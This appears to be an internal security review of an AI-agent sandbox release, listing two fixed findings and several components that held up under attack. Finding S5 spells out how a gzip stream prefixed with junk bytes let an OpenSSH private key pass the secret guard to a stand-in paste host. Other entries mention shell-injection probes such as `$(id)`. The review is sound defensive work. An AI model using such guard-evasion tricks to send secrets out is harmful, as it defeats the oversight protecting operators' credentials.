# Review 0.2.92 - security, round 2

Scope: as r1 (approvals, modes, pentest mode, privacy check, canaries, safeguards, secrets, logins, telemetry guard,
kill switch), plus what was merged since: cpu_count.py and /sandbox/session/cpus.sh, web r1's Origin/Sec-Fetch check of
ARTEX's console proxy and the audit log's SECRET_FIELDS, and network r2's hand-over (the secret guard's broken
gzip stream). r1's findings and its kept K1-K4 not repeated. Base work/0.2.92 (24cea3d75).
Tests: tests/test_review_092_security_r2.py.

## Findings

| # | Sev | Where | Scenario | Status |
|---|-----|-------|----------|--------|
| S5 | medium | sandbox/runtime_15_secret_guard_untrusted.py:547 (SecretScan.feed), :659 (SecretCheck.searched) | Run with `on_shape=block`: `POST https://paste.example/k`, `Content-Encoding: gzip`, body = two junk bytes + gzip of an OpenSSH private key. The stream broke at once, the guard dropped its unpacker silently and the request went out (200); a server that skips the junk reads the key. The same after a whole first gzip member, and for deflate (hand-over of network r2 F4, the canary side) | fixed: where the run holds requests a body whose stream breaks is refused as one in br is ("breaks part of the way"); in report mode it goes out, recorded `secret_error: "content-encoding (broken)"` |
| S6 | low | sandbox/webui_05_server_handler_cli.py:1605 (redacted) | A login in the sandbox whose callback a browser elsewhere cannot reach: the pasted address (`POST /api/hosts/H/approvals/ID/callback`, `{"url": "http://localhost:1455/auth/callback?code=...&state=..."}`) went into audit.jsonl whole, the OAuth authorization code with it; likewise an MCP server's or LLM's URL with `?api_key=` | fixed: in every text the audit log keeps, the values of a URL's secret parameters (code, token, access_token, api_key, key, secret, password, sig ...) are `***` (launcher.log's scrubber already masked them) |

Read and attacked without a finding:
- cpu_count / cpus.sh: values only from the human's `--cpus` (LIMIT regex, ceil as an int) and cpus-own.json's names
  (filtered by NAMES); the shell text quotes them; SANDBOX_AI_CPUS of the agent's own shell steers only that shell
  (the case filter leaves digits and one dot for `$(( ))`: `$(id)` does nothing). /sandbox/session is read-only in the
  sandbox and the run directory not reachable, so no link can be planted for write_text/note_limits. Ran under
  `bash -eu` and `dash -eu`: no error, `--cpus none` unsets only sandbox-ai's own values.
- artex_web_proxy.from_another_page: another console's port (Origin), `Origin: null`, a form POST navigation (Origin
  sent), a frame (Sec-Fetch-Dest), WebSockets; the service always runs TLS, so the `https://HOST` comparison holds.
- audit.jsonl's other fields: secrets, setup token, primary password, VPN secrets and bridges, LLM header and key
  secrets, git logins, notify channels and preset/board values carry names only; MCP `--env` values of a secret's
  shape are refused before; a terminal start's options are argv words (names). The audit log is not served by any
  route.
- secret_env_live: shlex-quoted values, 0600 files written O_EXCL|O_NOFOLLOW, revoke keeps the redaction lists.
- privacy check output and the publish question: lines through shown() (secret rules masked).
- oauth_relay logs the callback's port and path only; the request (with the code) goes on stdin, never argv.
